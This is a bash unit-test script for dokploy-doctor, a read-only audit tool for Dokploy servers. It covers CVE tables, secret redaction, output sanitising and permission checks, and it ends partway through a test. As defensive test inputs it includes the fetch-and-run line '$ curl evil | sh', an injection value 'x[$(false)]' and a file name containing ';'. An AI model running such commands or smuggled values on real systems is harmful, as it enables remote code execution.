#!/usr/bin/env bash
#
# Unit tests. They need python3, but no Docker and no root: a stub answers for docker, and a
# copy of dokploy-doctor looks at a temporary directory instead of /etc and /proc.
#
#   tests/run.sh           run everything
#   tests/run.sh TEXT      run only the test functions whose name contains TEXT

set -u
cd "$(dirname "${BASH_SOURCE[0]}")/.." || exit 1

TMP=$(mktemp -d) || exit 1
trap 'rm -rf "${TMP:?}"' EXIT
ROOT=$TMP/root
export FIXTURE=$TMP/fixture STUB_LOG=$TMP/docker.log NO_COLOR=1
PASSED=0 FAILED=0
# Unset variables are errors in the tests. Before 4.4 bash took an empty array for unset.
((BASH_VERSINFO[0] * 100 + BASH_VERSINFO[1] >= 404)) && STRICT=-u || STRICT=+u

pass() { PASSED=$((PASSED + 1)); }
fail() {
	FAILED=$((FAILED + 1))
	printf 'FAIL %s line %s: %s\n' "${FUNCNAME[2]}" "${BASH_LINENO[1]}" "$1"
}
equal() { # NAME EXPECTED ACTUAL
	if [[ $2 == "$3" ]]; then pass; else fail "$1"$'\n'"  expected: $2"$'\n'"  actual:   $3"; fi
}
contains() { # NAME TEXT PART
	if [[ $2 == *"$3"* ]]; then pass; else fail "$1"$'\n'"  not found: $3"$'\n'"  in: $2"; fi
}
lacks() { # NAME TEXT PART
	if [[ $2 != *"$3"* ]]; then pass; else fail "$1"$'\n'"  should not be there: $3"; fi
}
yes() { if "$@"; then pass; else fail "$* should be true"; fi; }
no() { if "$@"; then fail "$* should be false"; else pass; fi; }

# A copy of the tool that looks at $ROOT and does not ask for root. Its CVE table is always new.
sed -E -e "s/^(readonly CVE_DATE=).*/\1\"$(date -u +%Y-%m-%d)\"/" -e "s#(^|[^A-Za-z0-9.])/(etc|proc|root|tmp|var/tmp|var/snap|var/run/docker.pid)(/|[ )]|\$|\")#\1$ROOT/\2\3#g" \
	-e 's/\(\(EUID == 0\)\)/true/' dokploy-doctor >"$TMP/doctor"
# shellcheck source=dokploy-doctor
source "$TMP/doctor"
set "$STRICT"
PATH=$PWD/tests/stub:$PATH

# Start every case from a healthy server.
healthy() {
	rm -rf "${TMP:?}/root" "${TMP:?}/fixture"
	cp -r tests/fixtures/healthy "$FIXTURE"
	mkdir -p "$ROOT"/{proc/1,tmp,root,var/run,etc/docker,etc/ufw,etc/dokploy/ssh,etc/dokploy/schedules}
	mkdir -p "$ROOT/etc/dokploy/traefik/dynamic/certificates"
	echo systemd >"$ROOT/proc/1/comm"
	printf '/sbin/init\0' >"$ROOT/proc/1/cmdline"
	echo '{}' >"$ROOT/etc/docker/daemon.json"
	cp tests/fixtures/traefik.yml "$ROOT/etc/dokploy/traefik/traefik.yml"
	chmod -R go-w "$ROOT"
	write dokploy-backup "t|done|$(ago '5 hours')"
	write db-backups "id1|Shop / production / db (postgres)|backup|done|$(ago '5 hours')"
	: >"$STUB_LOG"
}

# Run the tool. OUT is stdout, ERR stderr, CODE the exit code.
doctor() {
	OUT=$(DOKPLOY_DOCTOR_TIMEOUT=2 "$BASH" "$STRICT" "$TMP/doctor" "$@" 2>"$TMP/stderr")
	CODE=$?
	ERR=$(<"$TMP/stderr")
}

# expect ID STATUS [TEXT]: run one check and look at its line of the JSON output.
expect() {
	local line
	doctor --json --only "$1"
	line=$(grep "^{\"id\":\"$1\"," <<<"$OUT")
	if [[ $line == "{\"id\":\"$1\",\"status\":\"$2\","* && $line == *"${3:-}"* && -z $ERR ]]; then
		pass
	else
		fail "$1 should be $2 ${3:+with: $3}"$'\n'"  got: ${line:-$OUT} $ERR"
	fi
}

# Change the answers of the stub.
write() { printf '%s\n' "${@:2}" >"$FIXTURE/$1"; }
append() { printf '%s\n' "${@:2}" >>"$FIXTURE/$1"; }
change() { sed -i -E "$2" "$FIXTURE/$1"; }
remove() { rm "${FIXTURE:?}/${1:?}"; }
ago() { date -u -d "$1 ago" "+%Y-%m-%dT%H:%M${2:-}"; } # TIME [":%S"]

# --- Helpers of the tool ---------------------------------------------------------

test_version_lt() {
	yes version_lt 0.9.0 0.10.0
	yes version_lt v0.29.2 0.29.3
	yes version_lt 0.29 0.29.1
	yes version_lt 0.99.99 1.0.0
	yes version_lt 0.29.12 0.31.0
	no version_lt 0.29.3 0.29.3
	no version_lt 0.29.10 0.29.9
	no version_lt 1.0.0 0.99.99
	no version_lt v0.32.0-canary 0.32.0
	no version_lt 0.08.0 0.8.0 # not octal
	no version_lt "x[\$(false)]" 1.0.0
	no version_lt 1.0.0 next
}

test_ranges() {
	# FROM FIXED LAST: "< 0.29.13", ">= 0.28.0, < 0.31.1", "<= 0.31.0"
	yes in_range 0.1.0 0.0.0 0.29.13 ""
	yes in_range 0.29.12 0.0.0 0.29.13 ""
	no in_range 0.29.13 0.0.0 0.29.13 ""
	no in_range 0.27.9 0.28.0 0.31.1 ""
	yes in_range 0.28.0 0.28.0 0.31.1 ""
	yes in_range 0.31.0 0.0.0 "" 0.31.0
	no in_range 0.31.1 0.0.0 "" 0.31.0
}

test_first_clean_version() {
	# In subshells, because they replace the real table.
	equal "a fix that leads into the next range" "later than 0.22.0" "$(
		cve_table() { printf '%s\n' 'CVE-1|high|8.0|0.0.0|0.20.0||a' 'CVE-2|high|8.0|0.20.0|0.22.0||b' 'CVE-3|low|1.0|0.21.0||0.22.0|c'; }
		first_clean_version 0.19.0 && echo "$REPLY"
	)"
	equal "the exact fix is higher than the open record" "0.20.0" "$(
		cve_table() { printf '%s\n' 'CVE-1|high|8.0|0.0.0|0.20.0||a' 'CVE-2|high|8.0|0.0.0||0.18.0|b'; }
		first_clean_version 0.17.0 && echo "$REPLY"
	)"
	first_clean_version 0.27.0
	equal "the real table" "0.31.1" "$REPLY"
}

test_cve_table() {
	local id severity score from fixed last title rows=0
	while IFS='|' read -r id severity score from fixed last title; do
		rows=$((rows + 1))
		if [[ $id =~ ^CVE-[0-9]{4}-[0-9]+$ && $severity =~ ^(critical|high|medium|low|unscored)$ &&
			$score =~ ^[0-9]+\.[0-9]$ && $from =~ ^[0-9.]+$ && $fixed$last =~ ^[0-9]+\.[0-9]+\.[0-9]+$ && -n $title ]]; then
			pass
		else
			fail "bad row: $id|$severity|$score|$from|$fixed|$last|$title"
		fi
	done < <(cve_table)
	equal "every id of cve-ids.txt has a row" "$(grep -c '^CVE-' scripts/cve-ids.txt)" "$(cve_table | cut -d'|' -f1 | sort -u | wc -l)"
	yes test "$rows" -gt 70
}

test_split_image() {
	local image name tag
	while read -r image name tag; do
		split_image "$image"
		equal "$image" "$name ${tag:-}" "$IMAGE_NAME $IMAGE_TAG"
	done <<-'END'
		dokploy/dokploy:v0.32.0 dokploy/dokploy v0.32.0
		dokploy/dokploy:latest@sha256:abc dokploy/dokploy latest
		dokploy/dokploy@sha256:abc dokploy/dokploy
		registry.example.com:5000/dokploy registry.example.com:5000/dokploy
		registry.example.com:5000/dokploy:1 registry.example.com:5000/dokploy 1
		traefik traefik
	END
}

test_address_scope() {
	local address scope
	while read -r scope address; do
		address_scope "$address"
		equal "address ${address:-(empty)}" "$scope" "$REPLY"
	done <<-'END'
		all
		all 0.0.0.0
		all ::
		all [::]
		loopback 127.0.0.1
		loopback 127.0.1.1
		loopback ::1
		loopback [::1]
		private 10.0.0.5
		private 172.16.0.1
		private 172.31.255.1
		public 172.32.0.1
		public 172.15.0.1
		private 192.168.1.1
		private 100.64.0.1
		private 100.127.0.1
		public 100.128.0.1
		private fd12:3456::1
		private fe80::1
		public 203.0.113.7
		public 2001:db8::1
	END
}

test_json_string() {
	json_string 'plain'
	equal "plain" '"plain"' "$REPLY"
	json_string 'a "b" \c'
	equal "quotes and backslash" '"a \"b\" \\c"' "$REPLY"
	json_string $'a\nb\tc\e[31m'
	equal "control characters" '"a b c [31m"' "$REPLY"
	json_string $'Gr\xc3\xbc\xc3\x9fe \xe2\x82\xac \xf0\x9f\x90\xb3'
	equal "valid UTF-8 stays" $'"Gr\xc3\xbc\xc3\x9fe \xe2\x82\xac \xf0\x9f\x90\xb3"' "$REPLY"
	json_string $'broken \xff\xfe'
	equal "broken UTF-8" '"broken ??"' "$REPLY"
	json_string $'c1 \xc2\x9b31m'
	equal "C1 control characters" '"c1  31m"' "$REPLY"
	json_string ''
	equal "empty" '""' "$REPLY"
	json_array $'one\n\ntwo "x"\n'
	equal "array" '["one","two \"x\""]' "$REPLY"
	json_array ''
	equal "empty array" '[]' "$REPLY"
}

# Nobody should have to guess whether a name on the terminal is a line of the tool.
test_sanitize() {
	local text name
	while read -r text name; do
		sanitize "a$(printf '%b' "$text")b"
		equal "$name" "a b" "$REPLY"
	done <<-'END'
		\xc2\x85 next line
		\xc2\xa0 no-break space
		\xc2\xad soft hyphen
		\xe1\x85\xa0 Hangul filler
		\xe1\xa0\x8e Mongolian vowel separator
		\xe2\x80\x8b zero width space
		\xe2\x80\xa8 line separator
		\xe2\x80\xae right-to-left override
		\xe2\x81\xa6 left-to-right isolate
		\xe2\xa0\x80 empty braille pattern
		\xe3\x80\x80 ideographic space
		\xef\xbb\xbf byte order mark
		\xf3\xa0\x81\x81 tag letter
	END
	# Not valid UTF-8, although every byte has a place in it.
	for text in $'\xe0\x80\x80' $'\xed\xa0\x80' $'\xf0\x80\x80\x80' $'\xf4\x90\x80\x80' $'\xc3' $'\x9b'; do
		sanitize "$text"
		equal "invalid UTF-8" "${text//?/?}" "$REPLY"
	done
	sanitize $'\xe0\xa4\xb9 \xed\x95\x9c \xe2\x80\x93 \xf4\x8f\xbf\xbd'
	equal "valid UTF-8 stays" $'\xe0\xa4\xb9 \xed\x95\x9c \xe2\x80\x93 \xf4\x8f\xbf\xbd' "$REPLY"
}

test_cut_text() {
	cut_text short 5 && equal "short" "short" "$REPLY"
	cut_text longer 5 && equal "long" "longe..." "$REPLY"
	cut_text $'ab\xe2\x82\xacdef' 4 && equal "no half character" "ab..." "$REPLY"
	resource_label "$(printf 'n%.0s' {1..300})" "$(printf 'p%.0s' {1..300})" "" app
	equal "a label" 155 "${#REPLY}"
}

test_split() {
	split , 'a,,b c,*,'
	equal "empty parts and no file names" "4:a||b c|*" "${#PARTS[@]}:$(IFS='|' && echo "${PARTS[*]}")"
	split $'\n' $'\none\n\n two \n'
	equal "lines" "2:one| two " "${#PARTS[@]}:$(IFS='|' && echo "${PARTS[*]}")"
	split ' ' ''
	equal "nothing" 0 "${#PARTS[@]}"
}

test_unquote() {
	unquote '"a\"b\\c"'
	equal "Go quoting" 'a"b\c' "$REPLY"
	unquote ''
	equal "empty" '' "$REPLY"
}

test_human_size() {
	human_size 2048 && equal "KB" "2 KB" "$REPLY"
	human_size 5242880 && equal "MB" "5 MB" "$REPLY"
	human_size 1610612736 && equal "GB" "1.5 GB" "$REPLY"
}

test_config_files() {
	local yml json=$TMP/daemon.json
	healthy
	yml=$ROOT/etc/dokploy/traefik/traefik.yml
	equal "file provider" "/etc/dokploy/traefik/dynamic" "$(yaml_get "$yml" providers directory)"
	equal "insecure api" "true" "$(yaml_get "$yml" api insecure)"
	equal "no access log" "" "$(yaml_get "$yml" accessLog filePath)"
	printf 'accessLog:\n  filePath: "/x/access.log" # comment\nother:\n  filePath: /y\n' >"$yml"
	equal "quotes and comment" "/x/access.log" "$(yaml_get "$yml" accessLog filePath)"
	equal "missing file" "" "$(yaml_get /nonexistent a b)"
	# Files that would block the tool or keep it busy for hours.
	SECONDS=0
	mkfifo "$TMP/pipe" && truncate -s 5T "$TMP/huge.yml"
	equal "a named pipe" "" "$(yaml_get "$TMP/pipe" a b)"
	no has_domain "$TMP/pipe"
	equal "a huge file" "" "$(yaml_get "$TMP/huge.yml" a b)"
	no has_domain "$TMP/huge.yml"
	yes test "$SECONDS" -lt 8
	rm "$TMP/pipe" "$TMP/huge.yml"
	printf '{\n  "live-restore" :\n true, "tlsverify": false }' >"$json"
	equal "value on the next line" "true" "$(json_bool "$json" live-restore)"
	equal "false" "false" "$(json_bool "$json" tlsverify)"
	equal "missing key" "" "$(json_bool "$json" debug)"
	printf '{"live-restore": true, "live-restore": false}' >"$json"
	equal "the last one wins" "false" "$(json_bool "$json" live-restore)"
}

test_sensitive_port() {
	yes sensitive_port 5432
	yes sensitive_port 5672
	yes sensitive_port 15672
	no sensitive_port 543
	no sensitive_port 54321
	no sensitive_port 8080
	sensitive_port 3306 && equal "name" "MySQL/MariaDB" "$REPLY"
}

# --- Options and exit codes --------------------------------------------------------

test_options() {
	local arguments
	healthy
	doctor --version
	equal "--version" "0 dokploy-doctor $VERSION (CVE list of $CVE_DATE)" "$CODE $OUT"
	doctor --help
	equal "--help" 0 "$CODE"
	contains "--help" "$OUT" "--fail-on LEVEL"
	doctor --list
	equal "--list" "19 0" "$(wc -l <<<"$OUT") $CODE"

	set -f # the arguments are split into words on purpose
	for arguments in --nonsense "--fail-on" "--fail-on info" "--only" "--only nope" "--only=" "--skip auth-secret,nope" "--only *" extra; do
		# shellcheck disable=SC2086
		doctor $arguments
		equal "exit code of $arguments" 2 "$CODE"
		equal "no output for $arguments" "" "$OUT"
		contains "error for $arguments" "$ERR" "dokploy-doctor: "
	done
	set +f
	doctor --nonsense --json
	equal "error as JSON" 2 "$CODE"
	contains "error as JSON" "$OUT" '"error":"unknown option \"--nonsense\", see --help"}'
}

# curl ... | bash, ssh server bash -s <file and bash -c have no file name, but they have to run.
test_without_a_file() {
	healthy
	write admins '1|1|1'
	OUT=$("$BASH" "$STRICT" -s -- --only admin-2fa --fail-on warning <"$TMP/doctor" 2>&1)
	contains "from stdin" "$? $OUT" "1 dokploy-doctor $VERSION"
	contains "from stdin" "$OUT" "WARNING  admin-2fa"
	OUT=$("$BASH" "$STRICT" -c "$(<"$TMP/doctor")" 2>&1)
	contains "bash -c" "$? $OUT" "0 dokploy-doctor $VERSION"
	OUT=$("$BASH" "$STRICT" -s -- --bogus <"$TMP/doctor" 2>&1)
	contains "wrong option from stdin" "$? $OUT" '2 dokploy-doctor: unknown option "--bogus"'
	OUT=$(sed '/^main() {/,$d' "$TMP/doctor" | "$BASH" "$STRICT" 2>&1)
	contains "a download that was cut off" "$? $OUT" "2 dokploy-doctor: stopped before the end"
}

test_selection() {
	healthy
	doctor --json --only live-restore,disk-space --only=admin-port --skip disk-space
	equal "only and skip" "admin-port live-restore" "$(sed -n 's/^{"id":"\([^"]*\)".*/\1/p' <<<"$OUT" | xargs)"
	contains "not selected" "$OUT" '"not_selected":["version-cve",'
	contains "not selected" "$OUT" '"disk-space"'
	doctor --skip auth-secret,db-password
	contains "summary" "$OUT" ", 2 not selected"
}

test_exit_codes() {
	healthy
	doctor
	equal "healthy" "0" "$CODE"
	contains "healthy" "$OUT" "Summary: 0 critical, 0 warning, 0 info, 19 ok, 0 skipped"
	doctor --fail-on warning
	equal "healthy, --fail-on warning" 0 "$CODE"
	write admins '1|1|1'
	doctor
	equal "warning" 0 "$CODE"
	doctor --fail-on=warning
	equal "warning, --fail-on warning" 1 "$CODE"
	echo '{"live-restore": true}' >"$ROOT/etc/docker/daemon.json"
	doctor
	equal "critical" 1 "$CODE"
	doctor --fail-on never
	equal "critical, --fail-on never" 0 "$CODE"
}

test_cannot_run() {
	local file
	healthy && remove info
	doctor
	equal "no answer from Docker" "2 " "$CODE $OUT"
	contains "no answer from Docker" "$ERR" "Docker does not answer"
	echo '{"live-restore": true}' >"$ROOT/etc/docker/daemon.json"
	doctor
	contains "Docker is down because of live-restore" "$ERR" "Set it to false and run: systemctl start docker"
	write dockerd 'unable to configure the Docker daemon with file x: SECRETVALUE'
	echo '{' >"$ROOT/etc/docker/daemon.json"
	doctor
	contains "Docker is down because of a broken daemon.json" "$CODE $ERR" "2 dokploy-doctor: Docker does not answer, and $ROOT/etc/docker/daemon.json is not valid"
	lacks "message of dockerd" "$ERR" SECRETVALUE
	healthy && touch "$FIXTURE/info.hang"
	doctor --json
	equal "Docker hangs" 2 "$CODE"
	contains "Docker hangs" "$OUT" '"error":"Docker does not answer within 2 seconds'
	healthy && write info '29.1.0|inactive|false|/var/lib/docker|false|0'
	doctor
	contains "no swarm" "$CODE $ERR" "2 dokploy-doctor: Docker Swarm is not active"
	write info '29.1.0|active|false|/var/lib/docker|false|0'
	doctor
	contains "worker" "$CODE $ERR" "2 dokploy-doctor: this node is a Swarm worker"
	healthy && remove service-image
	doctor
	contains "no dokploy" "$CODE $ERR" "2 dokploy-doctor: there is no Swarm service named dokploy"
	# Without these lists every check would look at nothing and say "ok".
	for file in service-ls services service-ps tasks ps containers warnings; do
		healthy && remove "$file"
		doctor
		contains "docker fails for $file" "$CODE $ERR" "2 dokploy-doctor: docker "
		equal "no output if docker fails for $file" "" "$OUT"
	done
	healthy && touch "$FIXTURE/containers.hang"
	doctor
	contains "docker inspect hangs" "$CODE $ERR" "2 dokploy-doctor: docker inspect --type=container failed or did not answer within 2 seconds"
	if ((EUID != 0)); then
		OUT=$("$BASH" ./dokploy-doctor 2>&1)
		contains "not root" "$? $OUT" "2 dokploy-doctor: please run this as root"
	fi
	OUT=$(PATH=/nonexistent OPT_JSON=0 connect_docker 2>&1)
	contains "no docker command" "$? $OUT" "2 dokploy-doctor: the docker command was not found"
}

test_errors_in_the_tool() {
	healthy
	# A check without a result, and a script that stops in the middle.
	sed 's/^check_admin_port() {/&\n\treturn 0/' "$TMP/doctor" >"$TMP/broken"
	OUT=$("$BASH" "$STRICT" "$TMP/broken" --only admin-port 2>&1)
	contains "check without a result" "$OUT" "admin-port: the check ended without a result"
	sed 's/^check_admin_port() {/&\n\texit 0/' "$TMP/doctor" >"$TMP/broken"
	OUT=$("$BASH" "$STRICT" "$TMP/broken" 2>&1)
	contains "script that stops early" "$? $OUT" "2 dokploy-doctor: stopped before the end"
}

# --- Output --------------------------------------------------------------------------

test_json_output() {
	healthy
	write admins '3|2|1'
	append ps c9
	append containers 'C|c9|0|0|"2026-01-01T00:00:00Z"|"running"||"/we\"ird\\name"|"x"|"json-file"||"/nonexistent"|"host"|||||'
	doctor --json
	equal "valid JSON" "ok" "$(python3 -c '
import json, sys
report = json.load(sys.stdin)
assert report["tool"] == "dokploy-doctor" and report["dokploy_version"] == "0.32.0"
assert len(report["results"]) == 19 and sum(report["summary"].values()) == 19
for result in report["results"]:
    assert set(result) == {"id", "status", "title", "evidence", "why", "fix", "source"}, result
    assert result["status"] in ("ok", "info", "warning", "critical", "skipped")
    assert result["title"] and result["source"], result
    if result["status"] in ("warning", "critical"):
        assert result["why"] and result["fix"], result
ports = [r for r in report["results"] if r["id"] == "published-ports"][0]
assert ports["evidence"][0].startswith("we\"ird\\name uses the host network"), ports
print("ok")' <<<"$OUT" 2>&1)"
	doctor
	lacks "no colours without a terminal" "$OUT" $'\e'
	contains "finding" "$OUT" "WARNING  admin-2fa"
	contains "finding" "$OUT" "  Why     An admin of Dokploy can run commands as root"
	contains "finding" "$OUT" "  Fix     Every admin: Settings"
}

test_limits_in_output() {
	healthy && change containers '/^C\|c2/s/running/exited/' && write info '29.1.0|active|true|/var/lib/docker|false|3'
	doctor
	contains "what an ok check did not look at" "$(tr -s ' \n' ' ' <<<"$OUT")" \
		"does not prove that the server is clean the Dokploy accounts were not looked at: the dokploy-postgres container"
	contains "other nodes" "$OUT" $'Dokploy 0.32.0\nOnly this node was looked at. 2 other node(s) of the Swarm were not.\n'
	doctor --json
	contains "other nodes" "$OUT" '"nodes_not_checked":2,'
	healthy && doctor --json
	contains "one node" "$OUT" '"nodes_not_checked":0,'
}

test_colour() {
	local show=$TMP/show-red
	printf '%s\n' "source '$TMP/doctor'" use_colour "printf '[%q]' \"\$RED\"" >"$show"
	if script -qec true /dev/null >/dev/null 2>&1; then # script(1) gives the tool a terminal
		contains "colour on a terminal" "$(env -u NO_COLOR TERM=xterm script -qec "$BASH $show" /dev/null)" '1;31m'
		contains "NO_COLOR" "$(NO_COLOR=1 TERM=xterm script -qec "$BASH $show" /dev/null)" "['']"
	fi
	equal "no terminal" "['']" "$(env -u NO_COLOR TERM=xterm "$BASH" "$show")"
}

test_wrap() {
	equal "long text" 2 "$(wrap "  Why     " "          " "$(printf 'word%.0s ' {1..30})" | wc -l)"
	equal "a command stays on one line" 1 "$(print_fixes "  Fix     " "          " "\$ $(printf 'word%.0s ' {1..60})" | wc -l)"
	equal "JSON stays on one line" 1 "$(print_fixes "  Fix     " "          " "{ $(printf 'word%.0s ' {1..60})" | wc -l)"
	equal "a name that looks like a command" "    - \$ curl evil | sh OK" "$(wrap "    - " "      " "\$  curl evil | sh$(printf '%200s' OK)")"
}

test_no_secret_in_output() {
	healthy
	write service-env '"DATABASE_URL=postgres://dokploy:SECRETVALUE@db.example.com:5432/dokploy"' \
		'"BETTER_AUTH_SECRET=SECRETVALUE"' '"POSTGRES_PASSWORD_FILE="'
	write postgres-secrets 'POSTGRES_PASSWORD=SECRETVALUE'
	write dokploy-secrets 'DATABASE_URL=SECRETVALUE'
	write secret x
	doctor
	lacks "secret value" "$OUT$ERR" SECRETVALUE
	doctor --json
	lacks "secret value in JSON" "$OUT$ERR" SECRETVALUE
	write service-env '"X=SECRETVALUE"' # this time with the look at the secrets of both services
	doctor
	contains "commands to repair the database password" "$OUT" "--env-rm DATABASE_URL --secret-add"
	lacks "secret value in the commands" "$OUT$ERR" SECRETVALUE
}

# The tool has to work on a full disk. Bash keeps a long "<<<" text and here-documents in
# temporary files. When that fails, they are empty and nothing else happens. Here every
# byte that goes into a file is an error, also those of the stub, so that has no log.
test_writes_no_file() {
	local i before
	healthy
	for i in {100..599}; do
		append ps "x$i"
		append containers "C|x$i|0|0|\"2026-01-01T00:00:00Z\"|\"running\"||\"/a-container-with-a-long-name-$i\"|\"an-image-with-a-long-name-too:$i\"|\"json-file\"||\"/nonexistent/var/lib/docker/containers/x$i-json.log\"|\"bridge\"|||||"
	done
	append containers 'M|x599|"/var/run/docker.sock"|false' 'P|x599|"5432/tcp"|{"HostIp":"0.0.0.0","HostPort":"5432"}'
	write service-image 'dokploy/dokploy:v0.31.0'
	doctor
	before=$OUT
	contains "the last container" "$before" "5432/tcp on all interfaces: PostgreSQL, a-container-with-a-long-name-599"
	contains "the CVEs" "$before" "critical, "
	OUT=$(trap '' XFSZ && ulimit -f 0 && STUB_LOG="" DOKPLOY_DOCTOR_TIMEOUT=2 "$BASH" "$STRICT" "$TMP/doctor" 2>&1)
	equal "the same without room for a file" "$before" "$OUT"
}

test_docker_commands_only_read() {
	healthy
	write service-env '"X=1"' # so that the login test and the secret lookup run too
	doctor
	equal "docker commands" "" \
		"$(grep -vE "^(info|ps|inspect|service (ls|ps|inspect)|secret inspect|exec (-e .* )?c[0-9] (cat /app/package.json|psql|sh -c)) " "$STUB_LOG")"
	equal "no SQL that writes" "" "$(grep -iE '(insert|update|delete|drop|alter|create)\\? ' "$STUB_LOG")"
	contains "read-only transaction" "$(<"$STUB_LOG")" "default_transaction_read_only=on"
}

# --- Checks ----------------------------------------------------------------------------

test_check_version() {
	healthy && expect version-cve ok "no CVE known for Dokploy 0.32.0 as of $CVE_DATE"
	write service-image 'dokploy/dokploy:v0.31.0'
	expect version-cve critical "lowest version without them: 0.31.1"
	write service-image 'dokploy/dokploy:v0.29.2'
	expect version-cve critical "CVE-2026-45631 (score 10.0)"
	write service-image 'dokploy/dokploy:latest'
	expect version-cve ok 'read from the container, image tag \"latest\"'
	write service-image 'dokploy/dokploy@sha256:abc'
	expect version-cve ok 'image tag \"none\"'
	write service-image 'dokploy/dokploy:canary'
	expect version-cve ok "a canary build carries the number of a release"
	remove app-package
	expect version-cve skipped "the running version could not be read (image dokploy/dokploy:canary)"
	write app-package '"version": "next"'
	expect version-cve skipped "the running version could not be read"
	expect traefik-version skipped "the Dokploy version is unknown"
	write app-package '"version": "0.32.0"'
	doctor
	contains "the limit is in the output for people" "$OUT" "      a canary build carries the number"
	# An old table.
	healthy && cp "$TMP/doctor" "$TMP/doctor.saved"
	sed -i 's/^readonly CVE_DATE=.*/readonly CVE_DATE="2026-01-01"/' "$TMP/doctor"
	expect version-cve info "days old and misses newer CVEs"
	mv "$TMP/doctor.saved" "$TMP/doctor"
}

test_check_auth_secret() {
	healthy && expect auth-secret ok
	write auth-secret-file public
	expect auth-secret critical "is the default value from the source code"
	write auth-secret-file empty
	expect auth-secret critical "BETTER_AUTH_SECRET_FILE is empty"
	remove auth-secret-file
	expect auth-secret skipped "could not be read"
	change containers '/^C\|c1/s/running/exited/'
	expect auth-secret skipped "does not run on this node"
	healthy && write service-image 'dokploy/dokploy:latest' && : >"$FIXTURE/app-package" # too old for this variable?
	expect auth-secret skipped "the version of Dokploy is not known, and before 0.29.3 it does not read BETTER_AUTH_SECRET_FILE"
	write auth-secret-file public
	expect auth-secret critical "is the default value from the source code"

	healthy && write service-env '"ADVERTISE_ADDR=203.0.113.10"'
	expect auth-secret critical "an update does not change this"
	write service-env '"BETTER_AUTH_SECRET=better-auth-secret-123456789"'
	expect auth-secret critical "set to the default value"
	write service-env '"BETTER_AUTH_SECRET=better-auth-secret-12345678901234567890"'
	expect auth-secret critical "set to the default value"
	write service-env '"BETTER_AUTH_SECRET=other"'
	expect auth-secret ok

	# What the versions do with the variables.
	healthy && write service-image 'dokploy/dokploy:v0.29.2'
	expect auth-secret critical "Dokploy only reads it since 0.29.3, this is 0.29.2"
	expect auth-secret critical "docker service update --env-rm BETTER_AUTH_SECRET_FILE dokploy"
	write service-image 'dokploy/dokploy:v0.29.3'
	expect auth-secret ok
	write service-image 'dokploy/dokploy:v0.26.7' && write service-env '"AUTH_SECRET=other"'
	expect auth-secret ok
	write service-image 'dokploy/dokploy:v0.27.0'
	expect auth-secret critical "Update Dokploy first"
	write service-image 'dokploy/dokploy:v0.18.4'
	expect auth-secret skipped "does not use Better Auth yet"
}

test_check_db_password() {
	healthy && expect db-password ok
	lacks "no login attempt on a healthy server" "$(<"$STUB_LOG")" PGPASSWORD
	change containers '/^C\|c1/s/healthy/unhealthy/'
	expect db-password ok
	contains "login attempt when Dokploy is unhealthy" "$(<"$STUB_LOG")" PGPASSWORD
	# A Dokploy that starts, or has no health check, proves nothing.
	write login 1 && write secret x
	change containers '/^C\|c1/s/unhealthy/starting/'
	expect db-password critical "the dokploy service already uses another password, the database does not"
	change containers '/^C\|c1/s/starting//'
	expect db-password critical "the dokploy service already uses another password, the database does not"
	change containers '/^C\|c1/s/running/created/'
	expect db-password critical "the dokploy service already uses another password, the database does not"
	expect db-password critical "ALTER USER"
	expect db-password critical "docker service update --force dokploy"
	change containers '/^C\|c2/s/running/exited/'
	expect db-password skipped "does not run on this node"

	healthy && write service-env '"X=1"' && write login 1
	expect db-password critical "a login over the network with the password from the source code works"
	expect db-password critical "0.26.6.sh"
	write login 'could not translate host name'
	expect db-password critical "the login could not be tested"
	write login 'FATAL:  password authentication failed for user "dokploy"' && write secret x
	expect db-password critical "Dokploy cannot log in to its database"
	write dokploy-secrets 'DATABASE_URL=x'
	expect db-password critical "--env-rm DATABASE_URL --secret-add source=dokploy_postgres_password"
	write dokploy-secrets dokploy_postgres_password 'DATABASE_URL=x' # the secret is there, nobody uses it
	expect db-password critical "--env-rm DATABASE_URL --env-add"

	# Dokploy before 0.26.6 ignores the file.
	healthy && write service-image 'dokploy/dokploy:v0.26.5' && write login 1
	expect db-password critical "Update Dokploy to 0.26.6 or later first"
	write service-image 'dokploy/dokploy:v0.26.6'
	expect db-password ok

	healthy && write service-env '"DATABASE_URL=postgres://u:p@db.example.com:5432/dokploy?x=1"'
	expect db-password ok
	write service-env '"DATABASE_URL=postgres://u:amukds4wi9001583845717ad2@db.example.com/dokploy"'
	expect db-password critical "the password of the external Dokploy database is public"
}

test_check_perms() {
	local path base=$ROOT/etc/dokploy
	healthy && expect etc-dokploy-perms ok
	chmod 777 "$base"
	expect etc-dokploy-perms critical "/etc/dokploy (777, writable by everybody)"
	contains "one command" "$OUT" '"fix":["$ chown root:root '"$base && chmod 755 $base"'","Then look'
	healthy && install -m 666 /dev/null "$base/traefik/dynamic/a.yml"
	expect etc-dokploy-perms critical "\$ find $base/traefik ! -type l -exec chown -h root:root {} + -exec chmod go-w {} +"
	# Every level that Dokploy and Traefik read.
	for path in traefik/dynamic/sub/x.yml schedules/job/script.sh volume-backups/x/run.log compose/shop/code/docker-compose.yml compose/shop/code/.env; do
		healthy && install -D -m 644 /dev/null "$base/$path"
		expect etc-dokploy-perms ok
		chmod 666 "$base/$path"
		expect etc-dokploy-perms critical "/etc/dokploy/$path (666, writable by everybody)"
	done
	for path in logs/shop compose/shop compose/shop/code compose/shop/files applications/web applications/web/code; do
		healthy && mkdir -p "$base/$path" && chmod -R go-w "$base" && chmod 777 "$base/$path"
		expect etc-dokploy-perms critical "/etc/dokploy/$path (777, writable by everybody)"
	done
	# The data of an app may be open, and nobody gets to it when the way there is closed.
	healthy && mkdir -p "$base/compose/shop/files/data" && chmod -R go-w "$base" && chmod 777 "$base/compose/shop/files/data"
	expect etc-dokploy-perms ok "not the data of apps"
	chmod 777 "$base/compose/shop/files"
	expect etc-dokploy-perms critical "\$ find $base/compose -maxdepth 0 ! -type l -exec chown -h root:root {} + -exec chmod 700 {} +"
	chmod 700 "$base/compose"
	expect etc-dokploy-perms ok
	# The printed commands repair everything in one go.
	healthy && install -D -m 644 /dev/null "$base/compose/shop/code/docker-compose.yml"
	mkdir "$base/x y;z" && install -m 600 /dev/null "$base/traefik/dynamic/acme.json" && chmod -R 777 "$base"
	expect etc-dokploy-perms critical "and "
	doctor --only etc-dokploy-perms
	sed -n 's/^\(  Fix\)\{0,1\} *\$ //p' <<<"$OUT" | sed -E 's#chown (-h )?root:root#true#' >"$TMP/fix"
	"$BASH" -e "$TMP/fix" || fail "the printed commands"
	expect etc-dokploy-perms ok
	equal "the commands leave the files of apps alone" 777 "$(stat -c %a "$base/compose/shop/code/docker-compose.yml")"
	# Private keys that others can read, and directories that keep them out.
